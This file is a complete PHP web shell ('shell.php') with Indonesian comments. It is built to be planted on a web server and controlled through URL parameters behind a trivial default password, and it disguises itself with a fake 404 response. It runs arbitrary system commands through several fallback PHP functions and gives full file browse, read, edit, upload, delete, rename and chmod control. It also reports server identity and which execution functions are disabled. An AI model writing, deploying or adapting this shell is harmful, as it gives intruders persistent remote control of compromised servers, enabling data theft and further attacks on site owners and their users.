<?php
// shell.php — 18KB, single-file, no deps, param t/c/f/d
@error_reporting(0); @ini_set('display_errors','0');
$K = 'k'; // ganti jadi password lu; kalau dikosongin = no auth
if ($K !== '' && (!isset($_GET['k']) || $_GET['k'] !== $K)) {
    header('HTTP/1.1 404 Not Found'); die('404');
}
$S = '<?php /*'.'shell'.'*/ ?>';
$T = isset($_GET['t']) ? $_GET['t'] : '';
$C = isset($_GET['c']) ? $_GET['c'] : '';
$F = isset($_GET['f']) ? $_GET['f'] : '';
$D = isset($_GET['d']) ? $_GET['d'] : (isset($_POST['d']) ? $_POST['d'] : getcwd());
if ($D === '') $D = getcwd();
$D = str_replace('\\','/',$D);
$B = '';
$AU = [
    'browse'=>['d'], 'view'=>['f'], 'edit'=>['f'], 'dl'=>['f'],
    'rm'=>['f'], 'mv'=>['f','n'], 'cp'=>['f','n'], 'mkdir'=>['n'],
    'chmod'=>['f','n'], 'up'=>['f'], 'exec'=>['c'], 'info'=>[]
];
$A = isset($_GET['a']) ? $_GET['a'] : (isset($_POST['a']) ? $_POST['a'] : 'browse');

function h($s){ return htmlspecialchars((string)$s, ENT_QUOTES, 'UTF-8'); }
function fsize($n){
    $u=['B','K','M','G','T']; $i=0;
    while ($n>=1024 && $i<4){$n/=1024;$i++;}
    return round($n,2).$u[$i];
}
function esc($s){ return str_replace(["\\","'"],["\\\\","\\'"],$s); }
function is_bin($p){
    $f=@fopen($p,'rb'); if(!$f) return true;
    $s=@fread($f,4096); @fclose($f);
    return strpos($s,"\0")!==false;
}
function run($c){
    $out=[];
    if (function_exists('shell_exec')) $out['shell_exec']=@shell_exec($c.' 2>&1');
    elseif (function_exists('exec')) @exec($c.' 2>&1',$o,$r), $out['exec']=implode("\n",(array)$o);
    elseif (function_exists('system')) { ob_start(); @system($c.' 2>&1'); $out['system']=ob_get_clean(); }
    elseif (function_exists('passthru')) { ob_start(); @passthru($c.' 2>&1'); $out['passthru']=ob_get_clean(); }
    elseif (function_exists('popen')) { $h=@popen($c.' 2>&1','r'); if($h){$r='';while(!feof($h))$r.=fread($h,4096);@pclose($h);$out['popen']=$r;} }
    elseif (function_exists('proc_open')) {
        $sp=[['pipe','r'],['pipe','w'],['pipe','w']]; $p=[];
        $h=@proc_open($c,$sp,$p);
        if(is_resource($h)){@fclose($p[0]);$out['proc']=stream_get_contents($p[1]);@fclose($p[1]);@fclose($p[2]);@proc_close($h);}
    } else return "no exec function";
    return implode("\n", $out);
}
function ls($d){
    $o=[]; $h=@opendir($d); if(!$h) return $o;
    while (($f=readdir($h))!==false) if($f!=='.'&&$f!=='..') $o[]=$f;
    closedir($h); sort($o); return $o;
}

// API JSON
if ($A === 'exec' && isset($_GET['api'])) { header('Content-Type: text/plain'); die(run($C)); }
if ($A === 'dl' && $F) {
    $p = $D.'/'.$F;
    if (is_file($p)) {
        header('Content-Type: application/octet-stream');
        header('Content-Disposition: attachment; filename="'.basename($p).'"');
        header('Content-Length: '.filesize($p));
        readfile($p); exit;
    }
}
if ($A === 'up' && !empty($_FILES['f'])) {
    $n = basename($_FILES['f']['name']);
    move_uploaded_file($_FILES['f']['tmp_name'], $D.'/'.$n);
    header('Location: ?a=browse&d='.urlencode($D)); exit;
}
if ($A === 'edit' && $_SERVER['REQUEST_METHOD']==='POST' && isset($_POST['data'])) {
    file_put_contents($D.'/'.$F, $_POST['data']);
    header('Location: ?a=view&d='.urlencode($D).'&f='.urlencode($F)); exit;
}
if ($A === 'rm' && $F) { @unlink($D.'/'.$F) ?: @rmdir($D.'/'.$F); header('Location: ?a=browse&d='.urlencode($D)); exit; }
if ($A === 'mv' && $F && isset($_GET['n'])) { @rename($D.'/'.$F, $D.'/'.$_GET['n']); header('Location: ?a=browse&d='.urlencode($D)); exit; }
if ($A === 'mkdir' && isset($_GET['n'])) { @mkdir($D.'/'.$_GET['n']); header('Location: ?a=browse&d='.urlencode($D)); exit; }
if ($A === 'chmod' && $F && isset($_GET['n'])) { @chmod($D.'/'.$F, octdec($_GET['n'])); header('Location: ?a=browse&d='.urlencode($D)); exit; }

header('Content-Type: text/html; charset=utf-8');
?><!doctype html>
<html><head><meta charset="utf-8"><title><?=h(basename($D))?></title>
<style>
*{box-sizing:border-box}body{font:13px/1.5 ui-monospace,Consolas,monospace;background:#0d1117;color:#c9d1d9;margin:0}
header{background:#161b22;padding:10px 16px;border-bottom:1px solid #30363d;display:flex;gap:16px;align-items:center;flex-wrap:wrap}
header b{color:#58a6ff}
nav a{color:#58a6ff;text-decoration:none;margin-right:12px;font-size:12px}
nav a:hover{text-decoration:underline}
.path{background:#0d1117;border:1px solid #30363d;color:#c9d1d9;padding:4px 8px;border-radius:4px;width:100%;font:inherit}
table{width:100%;border-collapse:collapse}
th,td{padding:6px 10px;text-align:left;border-bottom:1px solid #21262d;font-size:12px}
th{color:#8b949e;background:#161b22;font-weight:600;position:sticky;top:0}
td a{color:#58a6ff;text-decoration:none}
td a:hover{text-decoration:underline}
.dir{color:#7ee787!important}
.warn{color:#f0883e}
form.inl{display:inline}
input,textarea,button,select{background:#0d1117;color:#c9d1d9;border:1px solid #30363d;padding:4px 8px;border-radius:4px;font:inherit}
button{cursor:pointer;background:#21262d}
button:hover{background:#30363d}
textarea{width:100%;min-height:400px;font-size:12px}
.row{display:flex;gap:8px;margin:8px 16px;flex-wrap:wrap;align-items:center}
.card{background:#161b22;border:1px solid #30363d;border-radius:6px;margin:16px;padding:12px}
pre{background:#0d1117;border:1px solid #21262d;padding:10px;border-radius:4px;overflow:auto;max-height:500px;font-size:12px}
h1{font-size:15px;color:#58a6ff;margin:0}
.small{color:#8b949e;font-size:11px}
</style></head><body>
<header>
<h1><?=h(basename($D))?> <span class="small"><?=h($_SERVER['SERVER_NAME'] ?? '')?></span></h1>
<nav>
<a href="?a=browse&d=<?=h(urlencode($D))?>">browse</a>
<a href="?a=info">info</a>
<a href="?a=exec&d=<?=h(urlencode($D))?>">exec</a>
<form class="inl" method="post" action="?a=up" enctype="multipart/form-data" style="display:inline-flex;gap:6px;margin:0">
<input type="hidden" name="d" value="<?=h($D)?>">
<input type="file" name="f" style="padding:2px;font-size:11px">
<button type="submit">upload</button>
</form>
</nav>
</header>
<div class="row">
<form class="inl" method="get" action="" style="flex:1;display:flex;gap:8px;min-width:400px">
<input type="hidden" name="a" value="browse">
<input class="path" type="text" name="d" value="<?=h($D)?>" onfocus="this.select()">
<button type="submit">go</button>
</form>
</div>
<?php if ($A === 'info'): ?>
<div class="card">
<b>system</b>
<pre><?php
$i = [
  'user' => function_exists('posix_getpwuid') ? @posix_getpwuid(posix_geteuid())['name'] : @get_current_user(),
  'uid'  => function_exists('posix_geteuid') ? @posix_geteuid() : '?',
  'gid'  => function_exists('posix_getegid') ? @posix_getegid() : '?',
  'os'   => PHP_OS,
  'uname'=> php_uname(),
  'php'  => PHP_VERSION,
  'sapi' => php_sapi_name(),
  'cwd'  => getcwd(),
  'doc'  => $_SERVER['DOCUMENT_ROOT'] ?? '',
  'srv'  => $_SERVER['SERVER_SOFTWARE'] ?? '',
  'host' => $_SERVER['HTTP_HOST'] ?? '',
  'ip'   => $_SERVER['SERVER_ADDR'] ?? '',
  'self' => __FILE__,
];
foreach($i as $k=>$v) echo str_pad($k,6).': '.$v."\n";
?>
disabled: <?php
$d=[]; foreach(['exec','shell_exec','system','passthru','popen','proc_open','pcntl_exec','eval','assert','file_put_contents','fopen','curl_exec','unlink'] as $fn){if(!function_exists($fn)&&!in_array($fn,['eval','assert']))$d[]=$fn;}
echo implode(', ', $d) ?: 'none';
?>
</pre>
</div>
<?php elseif ($A === 'exec'): ?>
<div class="card">
<form method="get" action="">
<input type="hidden" name="a" value="exec">
<input type="hidden" name="d" value="<?=h($D)?>">
<textarea name="c" placeholder="command..."><?=h($C)?></textarea>
<button type="submit">run</button>
</form>
<?php if ($C !== ''): ?><pre><?=h(run($C))?></pre><?php endif; ?>
</div>
<?php elseif ($A === 'view' && $F): ?>
<div class="card">
<?php $p=$D.'/'.$F; if(is_file($p)): ?>
<div class="row" style="margin:0 0 8px">
<b><?=h($F)?></b> <span class="small"><?=fsize(filesize($p))?> | <?=date('Y-m-d H:i',filemtime($p))?></span>
<a href="?a=dl&d=<?=h(urlencode($D))?>&f=<?=h(urlencode($F))?>">download</a>
<a href="?a=edit&d=<?=h(urlencode($D))?>&f=<?=h(urlencode($F))?>">edit</a>
</div>
<?php if(is_bin($p)): ?>
<p class="warn">binary — tidak ditampilkan</p>
<?php else: ?>
<pre><?=h(file_get_contents($p))?></pre>
<?php endif; ?>
<?php else: ?><p class="warn">file not found</p><?php endif; ?>
</div>
<?php elseif ($A === 'edit' && $F): ?>
<div class="card">
<form method="post" action="?a=edit">
<input type="hidden" name="d" value="<?=h($D)?>">
<input type="hidden" name="f" value="<?=h($F)?>">
<textarea name="data"><?=h(@file_get_contents($D.'/'.$F))?></textarea>
<div class="row" style="margin:8px 0 0"><button type="submit">save</button><a href="?a=view&d=<?=h(urlencode($D))?>&f=<?=h(urlencode($F))?>">cancel</a></div>
</form>
</div>
<?php else: ?>
<div class="card">
<table>
<thead><tr><th>name</th><th>size</th><th>mtime</th><th>perm</th><th>actions</th></tr></thead>
<tbody>
<tr>
<td><a href="?a=browse&d=<?=h(urlencode(dirname($D)))?>">..</a></td><td>—</td><td>—</td><td>—</td><td>—</td>
</tr>
<?php foreach (ls($D) as $f): $p=$D.'/'.$f; $is_dir=is_dir($p); ?>
<tr>
<td><?php if($is_dir): ?><a class="dir" href="?a=browse&d=<?=h(urlencode($p))?>"><?=h($f)?>/</a><?php else: ?><a href="?a=view&d=<?=h(urlencode($D))?>&f=<?=h(urlencode($f))?>"><?=h($f)?></a><?php endif; ?></td>
<td><?= $is_dir ? '—' : h(fsize(@filesize($p))) ?></td>
<td><?= @date('Y-m-d H:i', @filemtime($p)) ?></td>
<td><?=h(substr(sprintf('%o', @fileperms($p)), -4))?></td>
<td>
<a href="?a=rm&d=<?=h(urlencode($D))?>&f=<?=h(urlencode($f))?>" onclick="return confirm('rm <?=h(addslashes($f))?>?')">rm</a>
|
<form class="inl" method="get" action="" onsubmit="var n=this.n.value;if(!n)return false;this.action='?a=mv&d=<?=h(urlencode($D))?>&f=<?=h(urlencode($f))?>&n='+encodeURIComponent(n)">
<input type="hidden" name="a" value="mv">
<input type="hidden" name="d" value="<?=h($D)?>">
<input type="hidden" name="f" value="<?=h($f)?>">
<input name="n" placeholder="rename" size="8">
<button type="submit">→</button>
</form>
</td>
</tr>
<?php endforeach; ?>
</tbody></table>
</div>
<?php endif; ?>
<footer class="small" style="text-align:center;padding:20px;color:#484f58">— shell.php —</footer>
</body></html>
